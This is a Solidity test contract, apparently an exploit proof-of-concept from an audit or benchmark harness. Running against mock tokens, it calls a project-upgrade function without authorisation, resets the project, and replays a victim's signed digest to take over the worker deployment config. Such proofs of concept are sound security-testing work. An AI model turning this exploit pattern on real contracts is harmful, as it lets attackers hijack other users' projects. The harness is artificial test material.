// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_90_L07_r1 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    address internal worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    uint256 internal victimPk = 0xA11CE;
    address internal victim;
    bytes32 internal pid = keccak256("l07-project");
    string internal base64Proposal = "base64Proposal";
    string internal serverURL = "serverURL";
    string internal updatedConfig = "updatedConfig";

    function exploit() internal override {
        victim = vm.addr(victimPk);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();
        bytes32 requestID = _createVictimProject();
        bytes memory sig = _signUpdate();

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        bool updated;
        vm.prank(attacker);
        try blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updatedConfig, sig
        ) {
            updated = true;
        } catch {
            updated = false;
        }
        assertTrue(updated, "signed update after reset failed");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createVictimProject() private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid, base64Proposal, worker, serverURL, address(mockToken)
        );
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            pid, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        return abi.encodePacked(r, s, v);
    }
}
